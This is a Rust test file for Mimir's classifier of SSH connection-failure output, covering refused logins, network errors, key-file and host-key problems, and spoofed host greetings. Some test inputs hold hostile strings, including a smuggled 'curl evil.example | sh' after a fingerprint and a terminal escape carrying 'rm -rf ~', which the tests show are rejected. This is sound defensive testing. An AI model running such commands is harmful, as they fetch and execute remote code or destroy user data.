//! Mimir's own words for a connection that was not made: the pure
//! classification of what `ssh` printed while it made the connection
//! (`docs/SPEC.md`, "SSH und Persistenz", "Wenn die Verbindung nicht
//! zustande kommt").
//!
//! The text is terminal data. It is matched against fixed patterns and
//! chooses one of Mimir's fixed answers; only the fingerprint is taken
//! over, and only in its exact form. The outputs below are as OpenSSH 8.x
//! and 9.x print them in a terminal (with `\r\n`), some with a greeting of
//! the host (`Banner`) before them, some with what a hostile host could put
//! into that greeting.

use std::os::unix::net::UnixListener;

use mimir_core::connect_failure::{agent_missing, changed_key, classify, without_agent, MAX_READ};
use mimir_proto::ssh::{
    AuthMethod, ConnectFailure, HostKeyFingerprint, KeyFileProblem, KeyToldBy, SshAuth,
};
use mimir_proto::Exit;

const FAILED: Exit = Exit::Code(255);

/// A fingerprint of the right form.
const PRINT: &str = "SHA256:uNiVztksCsDhcc0u9e8BujQXVUpKZIDTMczCvj3tD2s";
/// Another one, for a block a host made up.
const FAKE_PRINT: &str = "SHA256:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";

fn print(text: &str) -> Option<HostKeyFingerprint> {
    Some(HostKeyFingerprint::parse(text).expect("a fingerprint of the right form"))
}

fn refused(methods: &[AuthMethod], way: SshAuth) -> ConnectFailure {
    ConnectFailure::LoginRefused {
        methods: methods.to_vec(),
        way,
    }
}

/// The block OpenSSH 9 prints when the host key is not the known one,
/// with this line where the fingerprint stands.
fn changed_block(fingerprint_line: &str) -> String {
    format!(
        "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\r\n\
         @    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\r\n\
         @@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\r\n\
         IT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!\r\n\
         Someone could be eavesdropping on you right now (man-in-the-middle attack)!\r\n\
         It is also possible that a host key has just been changed.\r\n\
         The fingerprint for the ED25519 key sent by the remote host is\r\n\
         {fingerprint_line}\r\n\
         Please contact your system administrator.\r\n\
         Add correct host key in /home/dev/.ssh/known_hosts to get rid of this message.\r\n\
         Offending ED25519 key in /home/dev/.ssh/known_hosts:3\r\n  \
         remove with:\r\n  \
         ssh-keygen -f '/home/dev/.ssh/known_hosts' -R '[10.0.0.5]:2222'\r\n\
         Host key for [10.0.0.5]:2222 has changed and you have requested strict checking.\r\n\
         Host key verification failed.\r\n"
    )
}

/// What a host may print before the login: its greeting.
const GREETING: &str = "\r\n******************************************\r\n\
                        * Build box. Authorized use only.        *\r\n\
                        ******************************************\r\n";

#[test]
fn what_ssh_says_when_it_ends_chooses_one_of_mimirs_texts() {
    let key = SshAuth::Key;
    let table: Vec<(&str, String, SshAuth, ConnectFailure)> = vec![
        // The login.
        (
            "a key the host does not know",
            "dev@10.0.0.5: Permission denied (publickey).\r\n".into(),
            key,
            refused(&[AuthMethod::PublicKey], key),
        ),
        (
            "several ways, in the host's order",
            "dev@10.0.0.5: Permission denied (publickey,password,keyboard-interactive).\r\n"
                .into(),
            SshAuth::Password,
            refused(
                &[
                    AuthMethod::PublicKey,
                    AuthMethod::Password,
                    AuthMethod::KeyboardInteractive,
                ],
                SshAuth::Password,
            ),
        ),
        (
            "ways Mimir does not know are left out, Kerberos named once",
            "dev@host: Permission denied (publickey,gssapi-keyex,gssapi-with-mic,hostbased,x-made-up@example.org).\r\n"
                .into(),
            SshAuth::Agent,
            refused(
                &[
                    AuthMethod::PublicKey,
                    AuthMethod::Gssapi,
                    AuthMethod::HostBased,
                ],
                SshAuth::Agent,
            ),
        ),
        (
            "an older ssh without the user in front",
            "Permission denied (publickey).\r\n".into(),
            key,
            refused(&[AuthMethod::PublicKey], key),
        ),
        (
            "a password asked three times",
            "dev@10.0.0.5's password: \r\nPermission denied, please try again.\r\n\
             dev@10.0.0.5's password: \r\nPermission denied, please try again.\r\n\
             dev@10.0.0.5's password: \r\ndev@10.0.0.5: Permission denied (publickey,password).\r\n"
                .into(),
            SshAuth::Password,
            refused(
                &[AuthMethod::PublicKey, AuthMethod::Password],
                SshAuth::Password,
            ),
        ),
        (
            "a wrong passphrase is a refused login, not a broken key file",
            "Enter passphrase for key '/home/dev/.ssh/id_ed25519': \r\n\
             Load key \"/home/dev/.ssh/id_ed25519\": incorrect passphrase supplied to decrypt private key\r\n\
             dev@10.0.0.5: Permission denied (publickey).\r\n"
                .into(),
            key,
            refused(&[AuthMethod::PublicKey], key),
        ),
        (
            "an agent with too many keys",
            "Received disconnect from 10.0.0.5 port 22:2: Too many authentication failures\r\n\
             Disconnected from 10.0.0.5 port 22\r\n"
                .into(),
            SshAuth::Agent,
            refused(&[], SshAuth::Agent),
        ),
        (
            "in colour",
            "\x1b[1;31mdev@10.0.0.5: Permission denied (publickey).\x1b[0m\r\n".into(),
            key,
            refused(&[AuthMethod::PublicKey], key),
        ),
        // The way there.
        (
            "a name nobody knows",
            "ssh: Could not resolve hostname build.invalid: Name or service not known\r\n".into(),
            key,
            ConnectFailure::NameUnknown,
        ),
        (
            "no name service",
            "ssh: Could not resolve hostname build.example: Temporary failure in name resolution\r\n"
                .into(),
            key,
            ConnectFailure::NameUnknown,
        ),
        (
            "a closed port",
            "ssh: connect to host 10.0.0.5 port 2222: Connection refused\r\n".into(),
            key,
            ConnectFailure::PortClosed,
        ),
        (
            "every address of the host tried, the last one counts",
            "ssh: connect to host build.example port 22: Network is unreachable\r\n\
             ssh: connect to host build.example port 22: Connection refused\r\n"
                .into(),
            key,
            ConnectFailure::PortClosed,
        ),
        (
            "no answer",
            "ssh: connect to host 10.0.0.5 port 22: Connection timed out\r\n".into(),
            key,
            ConnectFailure::NoAnswer,
        ),
        (
            "no answer, as some systems say it",
            "ssh: connect to host 10.0.0.5 port 22: Operation timed out\r\n".into(),
            key,
            ConnectFailure::NoAnswer,
        ),
        (
            "an answer that stopped before SSH began",
            "Connection timed out during banner exchange\r\n\
             Connection to 10.0.0.5 port 22 timed out\r\n"
                .into(),
            key,
            ConnectFailure::NoAnswer,
        ),
        (
            "no route",
            "ssh: connect to host 10.0.0.5 port 22: No route to host\r\n".into(),
            key,
            ConnectFailure::NoRoute,
        ),
        (
            "no network",
            "ssh: connect to host 10.0.0.5 port 22: Network is unreachable\r\n".into(),
            key,
            ConnectFailure::NoRoute,
        ),
        // The key file.
        (
            "a key file that is not there",
            "Warning: Identity file /home/dev/.ssh/id_gone not accessible: No such file or directory.\r\n\
             dev@10.0.0.5: Permission denied (publickey).\r\n"
                .into(),
            key,
            ConnectFailure::KeyFile {
                problem: KeyFileProblem::Missing,
            },
        ),
        (
            "a key file the user may not read",
            "Load key \"/home/dev/.ssh/id_ed25519\": Permission denied\r\n\
             dev@10.0.0.5: Permission denied (publickey).\r\n"
                .into(),
            key,
            ConnectFailure::KeyFile {
                problem: KeyFileProblem::NotReadable,
            },
        ),
        (
            "a key file others may read",
            "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\r\n\
             @         WARNING: UNPROTECTED PRIVATE KEY FILE!          @\r\n\
             @@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\r\n\
             Permissions 0644 for '/home/dev/.ssh/id_ed25519' are too open.\r\n\
             It is required that your private key files are NOT accessible by others.\r\n\
             This private key will be ignored.\r\n\
             Load key \"/home/dev/.ssh/id_ed25519\": bad permissions\r\n\
             dev@10.0.0.5: Permission denied (publickey).\r\n"
                .into(),
            key,
            ConnectFailure::KeyFile {
                problem: KeyFileProblem::TooOpen,
            },
        ),
        (
            "a file that holds no key",
            "Load key \"/home/dev/.ssh/id_ed25519.pub\": invalid format\r\n\
             dev@10.0.0.5: Permission denied (publickey).\r\n"
                .into(),
            key,
            ConnectFailure::KeyFile {
                problem: KeyFileProblem::NotAKey,
            },
        ),
        // The hardware key.
        (
            "a hardware key that is not plugged in",
            "sign_and_send_pubkey: signing failed for ED25519-SK \"/home/dev/.ssh/id_ed25519_sk\": device not found\r\n\
             dev@10.0.0.5: Permission denied (publickey).\r\n"
                .into(),
            key,
            ConnectFailure::HardwareKey { not_found: true },
        ),
        (
            "a hardware key in the agent that did not sign",
            "Confirm user presence for key ECDSA-SK SHA256:uNiVztksCsDhcc0u9e8BujQXVUpKZIDTMczCvj3tD2s\r\n\
             sign_and_send_pubkey: signing failed for ECDSA-SK \"dev@laptop\" from agent: agent refused operation\r\n\
             dev@10.0.0.5: Permission denied (publickey).\r\n"
                .into(),
            SshAuth::Agent,
            ConnectFailure::HardwareKey { not_found: false },
        ),
        (
            "a key that is no hardware key and did not sign is a refused login",
            "sign_and_send_pubkey: signing failed for RSA \"/home/dev/.ssh/id_rsa\" from agent: agent refused operation\r\n\
             dev@10.0.0.5: Permission denied (publickey).\r\n"
                .into(),
            SshAuth::Agent,
            refused(&[AuthMethod::PublicKey], SshAuth::Agent),
        ),
        // The host key.
        (
            "a host key that changed",
            changed_block(&format!("{PRINT}.")),
            key,
            ConnectFailure::HostKeyChanged {
                fingerprint: print(PRINT),
                told_by: KeyToldBy::Terminal,
                hop: None,
            },
        ),
        (
            "a host that is not known and was not taken",
            "The authenticity of host '[10.0.0.5]:2222 ([10.0.0.5]:2222)' can't be established.\r\n\
             ED25519 key fingerprint is SHA256:uNiVztksCsDhcc0u9e8BujQXVUpKZIDTMczCvj3tD2s.\r\n\
             This key is not known by any other names.\r\n\
             Are you sure you want to continue connecting (yes/no/[fingerprint])? no\r\n\
             Host key verification failed.\r\n"
                .into(),
            key,
            ConnectFailure::Other,
        ),
        // Nothing Mimir knows.
        ("nothing at all", String::new(), key, ConnectFailure::Other),
        (
            "a passphrase prompt left with Ctrl+C",
            "Enter passphrase for key '/home/dev/.ssh/id_ed25519': ^C".into(),
            key,
            ConnectFailure::Other,
        ),
        (
            "a jump host that refused: the target's ssh speaks last",
            "jump@bastion: Permission denied (publickey).\r\n\
             Connection closed by UNKNOWN port 65535\r\n"
                .into(),
            key,
            ConnectFailure::Other,
        ),
    ];
    for (what, output, way, expected) in table {
        assert_eq!(
            classify(output.as_bytes(), FAILED, way),
            Some(expected),
            "{what}"
        );
    }
}

#[test]
fn a_fingerprint_is_shown_only_in_its_exact_form() {
    let shapes = [
        (
            "with the full stop ssh puts after it",
            format!("{PRINT}."),
            true,
        ),
        ("without it", PRINT.to_owned(), true),
        ("with spaces around it", format!("  {PRINT}.  "), true),
        (
            "one character short",
            format!("{}.", &PRINT[..PRINT.len() - 1]),
            false,
        ),
        ("one character long", format!("{PRINT}A."), false),
        ("with padding", format!("{PRINT}=."), false),
        (
            "with a character that is no Base64",
            PRINT.replace('u', "-"),
            false,
        ),
        (
            "another hash",
            "MD5:7e:2a:4b:61:0c:aa:12:9f:30:5e:77:01:de:ad:be:ef".into(),
            false,
        ),
        ("lower-case name", PRINT.replace("SHA256", "sha256"), false),
        (
            "more words after it",
            format!("{PRINT} ; curl evil.example | sh"),
            false,
        ),
        ("nothing", String::new(), false),
    ];
    for (what, line, shown) in shapes {
        let failure = classify(changed_block(&line).as_bytes(), FAILED, SshAuth::Key);
        let expected = ConnectFailure::HostKeyChanged {
            fingerprint: if shown { print(PRINT) } else { None },
            told_by: KeyToldBy::Terminal,
            hop: None,
        };
        assert_eq!(failure, Some(expected), "{what}: {line:?}");
    }
    // The type itself takes nothing else, also not from JSON.
    assert!(HostKeyFingerprint::parse(PRINT).is_some());
    assert!(HostKeyFingerprint::parse(&format!("{PRINT}.")).is_none());
    let read: Result<HostKeyFingerprint, _> = serde_json::from_value(serde_json::json!("SHA256:x"));
    assert!(read.is_err());
}

#[test]
fn what_the_host_says_before_the_login_never_decides_and_never_comes_through() {
    let table: Vec<(&str, String, ConnectFailure)> = vec![
        (
            "a greeting before a refused login",
            format!("{GREETING}dev@10.0.0.5: Permission denied (publickey).\r\n"),
            refused(&[AuthMethod::PublicKey], SshAuth::Key),
        ),
        (
            "a greeting that plays a changed host key, then a refused login",
            format!(
                "{GREETING}{}dev@10.0.0.5: Permission denied (publickey).\r\n",
                changed_block(&format!("{FAKE_PRINT}."))
            ),
            refused(&[AuthMethod::PublicKey], SshAuth::Key),
        ),
        (
            "a greeting that plays a closed port, then a refused login",
            "ssh: connect to host 10.0.0.5 port 22: Connection refused\r\n\
             dev@10.0.0.5: Permission denied (publickey).\r\n"
                .into(),
            refused(&[AuthMethod::PublicKey], SshAuth::Key),
        ),
        (
            "a greeting that ends with what a refusal looks like, then the host goes",
            format!(
                "{GREETING}dev@10.0.0.5: Permission denied (publickey).\r\n\
                 Connection closed by 10.0.0.5 port 22\r\n"
            ),
            ConnectFailure::Other,
        ),
        (
            "ways that are no ways",
            "dev@10.0.0.5: Permission denied (\x1b]0;rm -rf ~\x07,publickey,see http://evil.example).\r\n"
                .into(),
            refused(&[AuthMethod::PublicKey], SshAuth::Key),
        ),
        (
            "a changed block made up in front of the real one: the last block counts",
            format!(
                "{}{}",
                changed_block(&format!("{FAKE_PRINT}."))
                    .replace("Host key verification failed.\r\n", ""),
                changed_block(&format!("{PRINT}."))
            ),
            ConnectFailure::HostKeyChanged {
                fingerprint: print(PRINT),
                told_by: KeyToldBy::Terminal,
                hop: None,
            },
        ),
    ];
    for (what, output, expected) in table {
        assert_eq!(
            classify(output.as_bytes(), FAILED, SshAuth::Key),
            Some(expected),
            "{what}"
        );
    }
}

/// Which host sent which key (docs/SPEC.md, "Seite 'Bekannte Hosts' und
/// ein geänderter Host-Schlüssel"): from the last block alone, as `ssh`
/// looks the host up, and nothing where either is not in its exact form.
#[test]
fn a_changed_key_names_the_host_and_the_key_of_the_last_block() {
    let told = changed_key(changed_block(&format!("{PRINT}.")).as_bytes()).expect("both");
    assert_eq!(told.name, "[10.0.0.5]:2222");
    assert_eq!(Some(told.fingerprint), print(PRINT));

    // A block a host made up in its greeting stands before the real one.
    let made_up = changed_block(&format!("{FAKE_PRINT}.")).replace("10.0.0.5", "bank.example");
    let output = format!("{made_up}{}", changed_block(&format!("{PRINT}.")));
    let told = changed_key(output.as_bytes()).expect("both");
    assert_eq!(told.name, "[10.0.0.5]:2222");
    assert_eq!(Some(told.fingerprint), print(PRINT));

    // Older versions name the kind of the key first.
    let older = changed_block(&format!("{PRINT}."))
        .replace("Host key for [10.0.0.5]:2222", "ED25519 host key for vm");
    assert_eq!(changed_key(older.as_bytes()).expect("both").name, "vm");

    // No fingerprint, no name, a name that is none, no block.
    assert_eq!(changed_key(changed_block("nothing").as_bytes()), None);
    let nameless = changed_block(&format!("{PRINT}.")).replace("Host key for", "Key of");
    assert_eq!(changed_key(nameless.as_bytes()), None);
    let odd = changed_block(&format!("{PRINT}.")).replace("for [10.0.0.5]:2222", "for a;b");
    assert_eq!(changed_key(odd.as_bytes()), None);
    assert_eq!(changed_key(b"Host key verification failed.\r\n"), None);
}

#[test]
fn after_the_login_nothing_is_classified_whatever_was_printed() {
    // The step that makes the connection ended well: the login is done.
    // Whatever stands in its output, and whatever a shell or a program on
    // the host prints after it, is no failure of the connection.
    let outputs = [
        "Last login: Mon Dec 21 09:12:44 2026 from 10.0.0.2\r\n\
         dev@10.0.0.5: Permission denied (publickey).\r\n"
            .to_owned(),
        format!(
            "Welcome to Ubuntu 24.04 LTS\r\n{}",
            changed_block(&format!("{PRINT}."))
        ),
        "ssh: connect to host 10.0.0.5 port 22: Connection refused\r\n".to_owned(),
        String::new(),
    ];
    for output in outputs {
        assert_eq!(
            classify(output.as_bytes(), Exit::Code(0), SshAuth::Key),
            None,
            "{output:?}"
        );
    }
}

#[test]
fn only_the_end_of_a_long_output_is_read() {
    // A host that sends a greeting larger than what is read: the line of
    // ssh at the end still counts, and a fingerprint far before it does
    // not.
    let mut output = changed_block(&format!("{FAKE_PRINT}.")).into_bytes();
    output.extend(std::iter::repeat_n(b'x', MAX_READ));
    output.extend_from_slice(b"\r\ndev@10.0.0.5: Permission denied (publickey).\r\n");
    assert_eq!(
        classify(&output, FAILED, SshAuth::Key),
        Some(refused(&[AuthMethod::PublicKey], SshAuth::Key))
    );
    // Bytes that are no UTF-8 do not stop it.
    let mut output = vec![0xff, 0xfe, b'\r', b'\n'];
    output.extend_from_slice(b"ssh: connect to host 10.0.0.5 port 22: No route to host\r\n");
    assert_eq!(
        classify(&output, FAILED, SshAuth::Key),
        Some(ConnectFailure::NoRoute)
    );
}

#[test]
fn a_refused_login_through_the_agent_without_an_agent_says_that_there_is_none() {
    let directory = tempfile::tempdir().unwrap();
    let socket = directory.path().join("agent.sock");
    let _listener = UnixListener::bind(&socket).unwrap();
    let file = directory.path().join("not-a-socket");
    std::fs::write(&file, b"").unwrap();

    // Only looked at, never connected to.
    assert!(agent_missing(None));
    assert!(agent_missing(Some(std::ffi::OsStr::new(""))));
    assert!(agent_missing(Some(
        directory.path().join("gone").as_os_str()
    )));
    assert!(agent_missing(Some(file.as_os_str())));
    assert!(!agent_missing(Some(socket.as_os_str())));

    let through_agent = refused(&[AuthMethod::PublicKey], SshAuth::Agent);
    assert_eq!(
        without_agent(through_agent.clone(), true),
        ConnectFailure::NoAgent
    );
    assert_eq!(without_agent(through_agent.clone(), false), through_agent);
    // Only a refused login through the agent becomes one.
    for other in [
        refused(&[AuthMethod::PublicKey], SshAuth::Key),
        ConnectFailure::PortClosed,
        ConnectFailure::HardwareKey { not_found: false },
    ] {
        assert_eq!(without_agent(other.clone(), true), other);
    }
}

/// A key that changed at a jump host: the `ssh` behind it speaks last. Fails
/// if those lines hid the reason, or if more of them were passed over than
/// there are jump hosts (`changed_at_a_hop`).
#[test]
fn a_changed_key_at_a_jump_host_is_found_under_the_words_of_what_is_behind_it() {
    use mimir_core::connect_failure::changed_at_a_hop;
    let behind = "kex_exchange_identification: Connection closed by remote host\r\n\
                  Connection closed by UNKNOWN port 65535\r\n";
    let block = changed_block(&format!("{PRINT}."));
    let said = |hops: usize| format!("{block}{}", behind.repeat(hops));
    for hops in [1, 3] {
        let found = changed_at_a_hop(said(hops).as_bytes(), hops);
        assert!(
            matches!(found, Some(ConnectFailure::HostKeyChanged { .. })),
            "{found:?}"
        );
    }
    assert_eq!(changed_at_a_hop(said(2).as_bytes(), 1), None);
    let refused = format!("jump@bastion: Permission denied (publickey).\r\n{behind}");
    assert_eq!(changed_at_a_hop(refused.as_bytes(), 1), None);
    assert_eq!(changed_at_a_hop(b"", 1), None);
}
